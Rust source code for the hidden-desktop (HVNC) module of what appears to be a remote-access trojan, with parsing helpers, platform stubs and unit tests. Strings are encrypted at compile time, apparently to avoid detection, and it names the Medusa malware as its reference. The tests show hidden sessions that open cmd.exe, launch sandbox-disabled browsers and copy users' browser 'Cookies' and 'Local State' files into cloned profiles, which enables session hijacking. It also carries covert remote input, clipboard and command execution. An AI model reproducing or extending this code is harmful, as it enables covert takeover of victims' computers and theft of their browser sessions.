/// `hvnc:rect x y w h` - plain integers, no JSON needed for four numbers.
fn parse_rect_args(args: &str) -> Result<ViewRect, String> {
    let parts: Vec<&str> = args.split_whitespace().collect();
    if parts.len() != 4 {
        return Err(aes_str!("hvnc:rect expects: x y w h"));
    }
    let x = parts[0]
        .parse::<i32>()
        .map_err(|_| aes_str!("bad rect x"))?;
    let y = parts[1]
        .parse::<i32>()
        .map_err(|_| aes_str!("bad rect y"))?;
    let w = parts[2]
        .parse::<u32>()
        .map_err(|_| aes_str!("bad rect w"))?;
    let h = parts[3]
        .parse::<u32>()
        .map_err(|_| aes_str!("bad rect h"))?;
    ViewRect::new(x, y, w, h).ok_or_else(|| aes_str!("rect must be positive and non-zero"))
}

// ── Platform runtime dispatch ──────────────────────────────────────────

#[cfg(target_os = "windows")]
// hvnc.rs is itself loaded via #[path] from handlers/mod.rs, so the
// default child-module resolution would look in the wrong directory.
// Pin the file explicitly (relative to this file's directory, src/agent/).
#[path = "hvnc/imp.rs"]
mod imp;

#[cfg(not(target_os = "windows"))]
mod imp {
    // Non-Windows agents get honest errors, not fake success. The pure
    // layer above still compiles and is covered by host-side tests.
    // aes_str! expands to a relative `strcrypt_rt::decrypt` path, so the
    // import is needed even though the name looks unused.
    #[allow(unused_imports)]
    use crate::strcrypt_rt;

    pub fn start(
        _cfg: super::HvncConfig,
        _tx: tokio::sync::mpsc::Sender<Vec<u8>>,
        _req_id: u64,
    ) -> Result<String, String> {
        Err(strcrypt::aes_str!("HVNC is Windows-only"))
    }
    pub fn stop() -> Result<String, String> {
        Err(strcrypt::aes_str!("HVNC is Windows-only"))
    }
    pub fn status() -> Result<String, String> {
        Err(strcrypt::aes_str!("HVNC is Windows-only"))
    }
    pub fn input(_ev: super::InputEvent) -> Result<String, String> {
        Err(strcrypt::aes_str!("HVNC is Windows-only"))
    }
    pub fn set_rect(_r: super::ViewRect) -> Result<String, String> {
        Err(strcrypt::aes_str!("HVNC is Windows-only"))
    }
    pub fn clip_get() -> Result<String, String> {
        Err(strcrypt::aes_str!("HVNC is Windows-only"))
    }
    pub fn clip_set(_t: String) -> Result<String, String> {
        Err(strcrypt::aes_str!("HVNC is Windows-only"))
    }
    pub fn exec(_cmdline: String) -> Result<String, String> {
        Err(strcrypt::aes_str!("HVNC is Windows-only"))
    }
}

// ── Auto-show window classes ───────────────────────────────────────────

/// True for window classes that browsers spawn hidden on the HVNC desktop
/// and that the worker force-shows (Medusa auto-show equivalent). Pure so
/// the class list is host-testable.
pub fn is_autoshow_class(class: &str) -> bool {
    if class.starts_with("Chrome_WidgetWin_") {
        return true;
    }
    matches!(
        class,
        "Chrome_MessageWindow" | "MozillaWindowClass" | "MozillaDialogClass" | "OperaWindowClass"
    )
}

// ── Tests (pure layer; the Windows runtime has a manual checklist in
// tests/manual/a2-hvnc.md) ───────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn state_machine_happy_path() {
        let mut m = HvncMachine::default();
        assert_eq!(m.state, HvncState::Idle);
        m.begin_start().unwrap();
        assert_eq!(m.state, HvncState::Starting);
        m.mark_running().unwrap();
        assert!(m.accepts_control());
        m.begin_stop().unwrap();
        m.mark_stopped().unwrap();
        assert_eq!(m.state, HvncState::Idle);
    }

    #[test]
    fn state_machine_rejects_illegal_transitions() {
        let mut m = HvncMachine::default();
        assert!(m.mark_running().is_err(), "idle -> running must fail");
        assert!(m.mark_stopped().is_err(), "idle -> stopped must fail");
        m.begin_start().unwrap();
        assert!(m.begin_start().is_err(), "double start must fail");
        m.mark_running().unwrap();
        assert!(m.begin_start().is_err(), "start while running must fail");
        assert!(m.mark_running().is_err(), "double running must fail");
    }

    #[test]
    fn state_machine_failure_and_cleanup_path() {
        let mut m = HvncMachine::default();
        m.begin_start().unwrap();
        m.mark_failed("desktop_create_failed");
        assert_eq!(m.state, HvncState::Failed);
        assert_eq!(m.last_error.as_deref(), Some("desktop_create_failed"));
        // Stop from Failed is the legal cleanup path.
        m.begin_stop().unwrap();
        m.mark_stopped().unwrap();
        assert_eq!(m.state, HvncState::Idle);
        // Reset is a no-op outside Failed.
        m.mark_failed("x");
        m.reset_failed();
        assert_eq!(m.state, HvncState::Idle);
    }

    #[test]
    fn config_wire_roundtrip() {
        let cfg = HvncConfig {
            desktop_name: Some("hvnc0".into()),
            width: 1920,
            height: 1080,
            rect: Some(ViewRect {
                x: 10,
                y: 20,
                w: 800,
                h: 600,
            }),
            fps: 12,
            quality: 70,
            seed_explorer: false,
            browsers: vec!["chrome".into(), "firefox".into()],
            apps: vec![SeedApp {
                name: "shell".into(),
                exe: r"C:\Windows\System32\cmd.exe".into(),
                args: "/k whoami".into(),
            }],
            clipboard_sync: true,
            auto_show: false,
            install_hooks: true,
        };
        let wire = cfg.to_wire_json();
        let back = HvncConfig::from_wire_json(&wire).unwrap();
        assert_eq!(cfg, back);
    }

    #[test]
    fn config_wire_tolerates_missing_and_extra_fields() {
        let minimal = serde_json::json!([]);
        let cfg = HvncConfig::from_wire_json(&minimal).unwrap();
        assert_eq!(cfg, HvncConfig::default());

        let mut full = HvncConfig::default()
            .to_wire_json()
            .as_array()
            .unwrap()
            .clone();
        full.push(serde_json::json!("future-field"));
        let cfg2 = HvncConfig::from_wire_json(&serde_json::Value::Array(full)).unwrap();
        assert_eq!(cfg2, HvncConfig::default());
    }

    #[test]
    fn config_sanitized_clamps_ranges() {
        let cfg = HvncConfig {
            fps: 250,
            quality: 200,
            width: 999_999,
            height: 0,
            desktop_name: Some("bad\\name\u{0001}".into()),
            ..HvncConfig::default()
        }
        .sanitized();
        assert_eq!(cfg.fps, HVNC_MAX_FPS);
        assert_eq!(cfg.quality, 95);
        assert_eq!(cfg.width, HVNC_MAX_DIM);
        assert_eq!(cfg.height, 64);
        assert_eq!(cfg.desktop_name.as_deref(), Some("badname"));
    }

    #[test]
    fn parse_start_args_accepts_b64_and_raw_json() {
        let cfg = HvncConfig {
            fps: 20,
            ..HvncConfig::default()
        };
        let json = cfg.to_wire_json().to_string();
        let via_raw = parse_start_args(&json).unwrap();
        let via_b64 = parse_start_args(&BASE64.encode(json.as_bytes())).unwrap();
        assert_eq!(via_raw.fps, 20);
        assert_eq!(via_b64.fps, 20);
        assert!(parse_start_args("!!!not-b64-not-json!!!").is_err());
        assert_eq!(parse_start_args("").unwrap(), HvncConfig::default());
    }

    #[test]
    fn start_command_roundtrips_through_parse() {
        let cfg = HvncConfig {
            fps: 15,
            ..HvncConfig::default()
        };
        let cmd = build_start_command(&cfg);
        let args = cmd.strip_prefix("hvnc:start ").unwrap();
        let back = parse_start_args(args).unwrap();
        assert_eq!(back.fps, 15);
    }

    #[test]
    fn input_event_wire_roundtrip() {
        let events = vec![
            InputEvent::MouseMove { nx: 100, ny: 200 },
            InputEvent::MouseButton {
                button: 1,
                down: true,
                nx: 5,
                ny: 6,
            },
            InputEvent::MouseWheel {
                delta: -120,
                nx: 0,
                ny: 65535,
            },
            InputEvent::Key {
                vk: 0x0D,
                down: true,
            },
            InputEvent::Text("héllo €".into()),
        ];
        for ev in events {
            let json = ev.to_wire_json();
            let back = InputEvent::from_wire_json(&json).unwrap();
            assert_eq!(ev, back);
        }
    }

    #[test]
    fn input_event_rejects_unknown_type_and_oversize_text() {
        assert!(InputEvent::from_wire_json(&serde_json::json!([99, 0])).is_err());
        let big = "x".repeat(5000);
        assert!(InputEvent::from_wire_json(&serde_json::json!([INPUT_TEXT, big])).is_err());
    }

    #[test]
    fn input_command_roundtrips() {
        let ev = InputEvent::Key {
            vk: 0x41,
            down: true,
        };
        let cmd = build_input_command(&ev);
        let args = cmd.strip_prefix("hvnc:input ").unwrap();
        assert_eq!(parse_input_args(args).unwrap(), ev);
    }

    #[test]
    fn frame_line_roundtrip_and_rejects_garbage() {
        let meta = FrameMeta {
            seq: 42,
            ts_ms: 1_700_000_000_000,
            rect: ViewRect {
                x: 0,
                y: 0,
                w: 1280,
                h: 800,
            },
        };
        let line = format_frame_line(&meta, "AAAAbbbb");
        let (m, b64) = parse_frame_line(&line).unwrap();
        assert_eq!(m, meta);
        assert_eq!(b64, "AAAAbbbb");
        assert!(parse_frame_line("hvnc:frame|x|0|0,0,1,1|AA").is_none());
        assert!(parse_frame_line("hvnc:frame|1|2|0,0,0,0|AA").is_none());
        assert!(parse_frame_line("file:data|/x|644|AA").is_none());
    }

    #[test]
    fn event_line_roundtrip() {
        let detail = serde_json::json!({ "desktop": "d1234", "fps": 8 });
        let line = format_event_line(EVENT_STARTED, &detail);
        let (ev, d) = parse_event_line(&line).unwrap();
        assert_eq!(ev, EVENT_STARTED);
        assert_eq!(d, detail);
        assert!(parse_event_line("hvnc:event|!!!").is_none());
        assert!(parse_event_line("hvnc:frame|1|2|0,0,1,1|AA").is_none());
    }

    #[test]
    fn clip_line_roundtrip() {
        let line = format_clip_line(7, "aGVsbG8=");
        assert_eq!(parse_clip_line(&line), Some((7, "aGVsbG8=".to_string())));
        assert!(parse_clip_line("hvnc:clip|notanum|AA").is_none());
    }

    #[test]
    fn norm_to_rect_maps_corners_and_center() {
        let r = ViewRect {
            x: 100,
            y: 200,
            w: 1000,
            h: 500,
        };
        assert_eq!(map_norm_to_rect(&r, 0, 0), (100, 200));
        let (cx, cy) = map_norm_to_rect(&r, 32768, 32768);
        assert!((cx - 600).abs() <= 1 && (cy - 450).abs() <= 1);
        // Values above 65535 are clamped; the extreme corner maps to
        // x + w exactly (one past the last pixel, by design: 65535/65535).
        let (mx, my) = map_norm_to_rect(&r, 70000, 70000);
        assert_eq!((mx, my), (100 + 1000, 200 + 500));
    }

    #[test]
    fn desktop_to_absolute_full_range() {
        assert_eq!(desktop_to_absolute(1920, 1080, 0, 0), (0, 0));
        assert_eq!(desktop_to_absolute(1920, 1080, 1919, 1079), (65535, 65535));
        // Degenerate sizes must not divide by zero.
        let _ = desktop_to_absolute(0, 0, 10, 10);
    }

    #[test]
    fn view_rect_clamp() {
        let r = ViewRect {
            x: 100,
            y: 100,
            w: 2000,
            h: 2000,
        };
        let c = r.clamp_to(1920, 1080).unwrap();
        assert_eq!(
            c,
            ViewRect {
                x: 100,
                y: 100,
                w: 1820,
                h: 980
            }
        );
        assert!(ViewRect {
            x: 5000,
            y: 0,
            w: 10,
            h: 10
        }
        .clamp_to(1920, 1080)
        .is_none());
        assert!(ViewRect::new(0, 0, 0, 10).is_none());
    }

    #[test]
    fn browser_launch_lines_match_reference_switches() {
        let chrome =
            BrowserKind::Chrome.launch_line(r"C:\chrome\chrome.exe", r"C:\p\ChromeHvncData");
        assert!(chrome.contains("--no-sandbox"));
        assert!(chrome.contains("--disable-gpu"));
        assert!(chrome.contains("--user-data-dir=\"C:\\p\\ChromeHvncData\""));
        let ff = BrowserKind::Firefox.launch_line(r"C:\ff\firefox.exe", r"C:\p\FirefoxHvncData");
        assert!(ff.contains("-no-remote"));
        assert!(ff.contains("-profile \"C:\\p\\FirefoxHvncData\""));
        let edge = BrowserKind::Edge.launch_args("X");
        assert!(
            !edge.contains("--disable-3d-apis"),
            "edge line omits --disable-3d-apis"
        );
    }

    #[test]
    fn browser_tables_are_consistent() {
        for name in ["chrome", "edge", "brave", "opera", "vivaldi", "firefox"] {
            let kind = BrowserKind::from_name(name).unwrap();
            assert_eq!(kind.name(), name);
            assert!(!kind.clone_file_set().is_empty());
            assert!(!kind.exe_path_candidates().is_empty());
            assert!(kind.app_paths_subkey().ends_with(kind.exe_name()));
        }
        assert!(BrowserKind::from_name("netscape").is_none());
    }

    #[test]
    fn expand_env_path_substitutes_and_fails_closed() {
        let getenv = |var: &str| match var {
            "ProgramFiles" => Some(r"C:\Program Files".to_string()),
            _ => None,
        };
        let out = expand_env_path(r"{PF}\App\a.exe", &getenv).unwrap();
        assert_eq!(out, r"C:\Program Files\App\a.exe");
        // Unknown placeholder source -> None, never a half-expanded path.
        assert!(expand_env_path(r"{LAD}\a.exe", &getenv).is_none());
    }

    #[test]
    fn clone_profile_subset_copies_only_existing_listed_files() {
        let tmp = tempfile::tempdir().unwrap();
        let src = tmp.path().join("src");
        let dst = tmp.path().join("dst");
        std::fs::create_dir_all(src.join("Default").join("Network")).unwrap();
        std::fs::write(src.join("Local State"), b"ls").unwrap();
        std::fs::write(src.join("Default").join("Cookies"), b"ck").unwrap();
        std::fs::write(src.join("Default").join("Network").join("Cookies"), b"nck").unwrap();
        std::fs::write(src.join("Default").join("Cache.bin"), b"not-listed").unwrap();

        let copied =
            clone_profile_subset(&src, &dst, BrowserKind::Chrome.clone_file_set()).unwrap();
        assert_eq!(copied, 3);
        assert!(dst.join("Local State").is_file());
        assert!(dst.join("Default").join("Cookies").is_file());
        assert!(dst
            .join("Default")
            .join("Network")
            .join("Cookies")
            .is_file());
        assert!(!dst.join("Default").join("Cache.bin").exists());
    }

    #[test]
    fn autoshow_class_list() {
        assert!(is_autoshow_class("Chrome_WidgetWin_1"));
        assert!(is_autoshow_class("Chrome_MessageWindow"));
        assert!(is_autoshow_class("MozillaWindowClass"));
        assert!(!is_autoshow_class("Shell_TrayWnd"));
        assert!(!is_autoshow_class("Notepad"));
    }
}
